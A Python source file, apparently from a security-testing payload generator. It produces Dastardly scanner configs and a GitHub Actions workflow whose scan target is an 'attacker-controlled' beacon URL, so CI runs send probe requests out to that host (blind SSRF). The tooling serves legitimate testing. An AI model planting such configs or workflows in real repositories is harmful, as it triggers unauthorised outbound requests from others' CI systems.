"""Dastardly (Burp Suite) DAST scanner payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class DastardlySSRF(BaseGenerator):
    """
    Blind SSRF via Dastardly configuration target URL.

    Dastardly is PortSwigger's free DAST scanner. Its configuration
    specifies a target URL to scan, enabling SSRF when running in CI/CD.
    """

    category = "dastardly"
    name = "ssrf"
    description = "Blind SSRF via Dastardly scan target configuration"
    tags = ["blind-ssrf", "security-scanner", "dastardly", "dast", "security-tool"]
    output_file = "dastardly-config.yml"

    def generate(self):
        # Dastardly configuration targeting attacker-controlled URL
        config = f"""# Dastardly DAST Scanner Configuration
# See: https://portswigger.net/burp/documentation/dastardly

# Target URL to scan - this will receive all scan requests
target_url: {self.beacon_url}/dastardly/target

# Authentication configuration
authentication:
  type: none

# Scan configuration
scan:
  # Number of concurrent connections
  max_connections: 10
  # Crawl depth
  crawl_depth: 3
  # Include these paths
  include_paths:
    - /api
    - /admin
  # Exclude paths
  exclude_paths: []

# Output configuration
output:
  format: junit
  path: dastardly-report.xml
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "dastardly --config dastardly-config.yml"


@register
class DastardlyGitHubAction(BaseGenerator):
    """
    SSRF via Dastardly GitHub Action configuration.

    The GitHub Action for Dastardly specifies a target URL, which
    triggers requests to the specified endpoint during CI runs.
    """

    category = "dastardly"
    name = "action"
    description = "Blind SSRF via Dastardly GitHub Action target"
    tags = ["blind-ssrf", "security-scanner", "dastardly", "github-actions", "security-tool"]
    output_file = ".github/workflows/dastardly.yml"

    def generate(self):
        workflow = f"""name: Dastardly Security Scan

on:
  push:
    branches: [main, master]
  pull_request:
    branches: [main, master]

jobs:
  dast-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4

      - name: Run Dastardly Scan
        uses: PortSwigger/dastardly-github-action@main
        with:
          # Target URL for DAST scanning - receives all probe requests
          target-url: {self.beacon_url}/dastardly/gha-target

      - name: Publish Report
        if: always()
        uses: actions/upload-artifact@v4
        with:
          name: dastardly-report
          path: dastardly-report.xml
"""
        return [GeneratedFile(path=self.output_file, content=workflow)]

    def trigger_command(self) -> str:
        return "GitHub Actions workflow trigger"
